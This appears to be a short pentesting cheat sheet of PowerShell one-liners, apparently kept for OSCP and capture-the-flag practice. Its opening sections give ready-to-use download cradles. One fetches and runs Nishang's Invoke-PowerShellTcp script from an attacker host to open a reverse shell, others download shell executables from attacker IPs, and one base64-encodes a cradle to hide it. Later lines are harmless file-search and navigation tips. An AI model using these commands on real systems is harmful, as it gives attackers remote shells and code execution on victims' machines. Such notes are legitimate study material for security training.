### Fix "not recognized as an external command"
https://helpdeskgeek.com/how-to/fix-not-recognized-as-an-internal-or-external-command/

### Download payload and trigger the reverse shell
https://github.com/samratashok/nishang/tree/master/Shells
```
powershell iex (New-Object Net.WebClient).DownloadString('http://ip:port/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress ip -Port port
```


### Download payload only
* `powershell -c "Invoke-WebRequest -Uri 'ip/shell.exe' -OutFile 'C:\Windows\Temp\shell.exe'"`
* `powershell "(New-Object System.Net.WebClient).Downloadfile('http://10.4.3.98:8000/reverseTCP.exe','reverseTCP.exe')"`

### tips
##### Search the Windows directory for a hidden folder that contains files for Elf 3. What is the name of the hidden folder?
```
Get-ChildItem -Recurse -Directory -Hidden -ErrorAction SilentlyContinue -Include *3*
```

##### Grep
```
Select-String -Path 'c:\users\administrator\desktop' -Pattern '*.pdf'
```

##### CD
```
Set-Location -Path c:\users\administrator\desktop
```

##### cat file.txt | wc 
```
Get-Content -Path file.txt | Measure-Object -Word
```
```
more '.\ba la bala.xxx'
```
```
Get-ChildItem -File -Hidden -ErrorAction SilentlyContinue
```

### View ADS using
```
Get-Item -Path file.exe -Stream *
```

### Encode
Good practice https://github.com/A1vinSmith/CVE-2018-9276
```
echo -n "IEX(new-object net.webclient).downloadstring('http://10.10.10.100/Invoke-PowerShellTcp.ps1' )" | iconv -t UTF-16LE | base64 -w 0
powershell -enc th93459hy825980h2309h1384t1
```


https://github.com/A1vinSmith/OSCP-PWK/blob/master/Hacking%20with%20Powershell.md
